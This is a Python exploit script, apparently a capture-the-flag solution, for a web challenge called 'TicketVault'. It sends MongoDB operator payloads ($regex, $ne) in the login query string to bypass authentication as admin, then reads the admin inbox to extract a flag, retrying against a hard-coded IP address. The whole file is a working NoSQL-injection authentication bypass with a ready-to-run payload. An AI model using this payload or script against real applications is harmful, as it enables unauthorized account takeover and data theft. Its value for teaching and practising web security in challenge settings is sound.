#!/usr/bin/env python3
"""
TicketVault (web) — NoSQL operator injection via unsanitized query string.

Vulnerability
-------------
server.js calls `resolveLoginCredentials(req)` from utils/sanitize.js. That helper
sanitizes the *body* credentials but the deployed build also merges `req.query`
into the credentials object without sanitization. Express's query parser (qs,
"extended") turns `username[$regex]=...` into a nested object, so attacker
controlled Mongo operators reach the login query:

    db.collection('users').findOne({ username, password })

Sending `?username[$regex]=^admin$&password[$ne]=zzz` therefore matches the
admin account regardless of the password. The session then carries
`username = "admin"`, and GET /tickets returns the admin inbox containing the
incident post-mortem with the flag.

The instance is crash-looping / restarting frequently, so every request is
retried on nginx 502/503/504 until the app answers.
"""

import argparse
import http.client
import re
import sys
import time

FLAG_RE = re.compile(r"(?:MPTC|HTB|CTF|flag)\{[^}]*\}", re.I)

# qs parses `username[$regex]` into { username: { $regex: '^admin$' } }
LOGIN_PATH = "/login?username%5B%24regex%5D=%5Eadmin%24&password%5B%24ne%5D=zzz"


class Client:
    def __init__(self, host, port, timeout=10.0):
        self.host = host
        self.port = port
        self.timeout = timeout

    def request(self, method, path, body=None, ctype=None, cookie=None):
        conn = http.client.HTTPConnection(self.host, self.port, timeout=self.timeout)
        headers = {"User-Agent": "ticketvault-solve/1.0", "Connection": "close"}
        if cookie:
            headers["Cookie"] = cookie
        if ctype:
            headers["Content-Type"] = ctype
        data = body.encode() if isinstance(body, str) else body
        try:
            conn.request(method, path, body=data, headers=headers)
            resp = conn.getresponse()
            text = resp.read().decode("utf-8", "replace")
            set_cookie = resp.getheader("Set-Cookie")
            return resp.status, resp.getheader("Location"), text, (
                set_cookie.split(";")[0] if set_cookie else cookie
            )
        finally:
            conn.close()

    def retry(self, method, path, body=None, ctype=None, cookie=None,
              tries=60, delay=0.6):
        """Retry through nginx 502/503/504 while the app restarts."""
        status, loc, data, ck = 0, None, "", cookie
        for _ in range(tries):
            try:
                status, loc, data, ck = self.request(method, path, body, ctype, cookie)
            except OSError:
                status = 0
            if status not in (0, 502, 503, 504):
                return status, loc, data, ck
            time.sleep(delay)
        return status, loc, data, ck


def exploit(host, port, verbose=True):
    cli = Client(host, port)

    # Pre-flight: wait for the app to be reachable.
    cli.retry("GET", "/login", tries=120)

    # 1) Auth bypass: query-string Mongo operators (bypasses body sanitizer).
    status, loc, body, cookie = cli.retry(
        "POST", LOGIN_PATH, "", "application/x-www-form-urlencoded"
    )
    if verbose:
        print(f"[*] POST {LOGIN_PATH} -> {status} {loc!r}")
    if status != 302 or not cookie:
        raise SystemExit("[-] auth bypass failed (no session)")

    # 2) Read the admin inbox.
    status, _, body, _ = cli.retry("GET", "/tickets", cookie=cookie)
    if verbose:
        print(f"[*] GET /tickets -> {status} ({len(body)} bytes)")

    who = re.search(r"Logout \(([^)]*)\)", body)
    if verbose and who:
        print(f"[*] session user: {who.group(1)}")

    match = FLAG_RE.search(body)
    if not match:
        raise SystemExit("[-] flag not found in /tickets response")
    return match.group(0)


def main():
    ap = argparse.ArgumentParser(description="TicketVault NoSQLi login bypass")
    ap.add_argument("--host", default="144.217.91.111")
    ap.add_argument("--port", type=int, default=3001)
    args = ap.parse_args()

    flag = exploit(args.host, args.port)
    print(f"[+] FLAG: {flag}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
